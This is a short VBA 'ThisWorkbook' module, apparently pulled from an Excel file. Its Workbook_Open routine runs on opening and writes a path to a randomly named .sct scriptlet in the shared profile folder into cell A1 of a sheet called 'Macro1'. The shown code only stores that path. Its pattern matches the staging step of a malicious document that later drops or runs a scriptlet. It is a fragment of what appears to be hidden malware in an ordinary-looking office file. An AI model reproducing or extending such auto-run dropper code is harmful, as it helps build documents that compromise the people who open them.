Attribute VB_Name = "ThisWorkbook"
Attribute VB_Base = "0{00020819-0000-0000-C000-000000000046}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = True
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True
Sub Workbook_Open()
ActiveWorkbook.Sheets("Macro1").Range("A1").Value = Environ("allusersprofile") & "\NKtieMEFYtpS.sct"
End Sub
